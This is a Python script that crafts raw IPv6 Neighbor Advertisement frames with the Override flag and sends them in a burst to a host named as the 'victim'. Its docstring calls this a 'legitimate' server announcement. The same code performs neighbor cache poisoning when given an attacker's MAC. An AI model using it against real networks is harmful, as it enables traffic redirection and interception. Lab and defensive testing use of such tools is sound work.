#!/usr/bin/env python3
"""Developer-only legitimate Neighbor Advertisement sender using Python stdlib."""

import argparse
import ipaddress
import socket
import struct
import time


def checksum(payload):
    if len(payload) % 2:
        payload += b'\x00'
    value = sum(struct.unpack('!' + 'H' * (len(payload) // 2), payload))
    while value >> 16:
        value = (value & 0xffff) + (value >> 16)
    return (~value) & 0xffff


def mac_bytes(address):
    raw = bytes.fromhex(address.replace(':', ''))
    if len(raw) != 6:
        raise ValueError('Expected a six-byte MAC address')
    return raw


def frame_for(target, victim, server_mac, victim_mac):
    src = ipaddress.IPv6Address(target).packed
    dst = ipaddress.IPv6Address(victim).packed
    mac = mac_bytes(server_mac)
    dst_mac = mac_bytes(victim_mac)

    na = struct.pack('!BBHI16sBB6s', 136, 0, 0, 0x20000000, src, 2, 1, mac)
    pseudo = src + dst + struct.pack('!I3xB', len(na), 58)
    na = na[:2] + struct.pack('!H', checksum(pseudo + na)) + na[4:]
    ipv6 = struct.pack('!IHBB16s16s', 0x60000000, len(na), 58, 255, src, dst)
    ethernet = dst_mac + mac + struct.pack('!H', 0x86dd)
    return ethernet + ipv6 + na


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument('--target', required=True)
    ap.add_argument('--victim', required=True)
    ap.add_argument('--server-mac', required=True)
    ap.add_argument('--victim-mac', required=True)
    ap.add_argument('--iface', default='eth0')
    ap.add_argument('--count', type=int, default=100)
    ap.add_argument('--interval', type=float, default=0.02)
    args = ap.parse_args()
    if args.count < 1 or args.interval < 0:
        ap.error('count must be positive and interval must not be negative')
    frame = frame_for(args.target, args.victim, args.server_mac, args.victim_mac)
    with socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x86dd)) as sock:
        sock.bind((args.iface, 0))
        for i in range(args.count):
            if sock.send(frame) != len(frame):
                raise OSError('Incomplete Ethernet frame transmission')
            if i + 1 < args.count:
                time.sleep(args.interval)
    print(f'Legitimate Server NAs transmitted: {args.count}', flush=True)


if __name__ == '__main__':
    main()
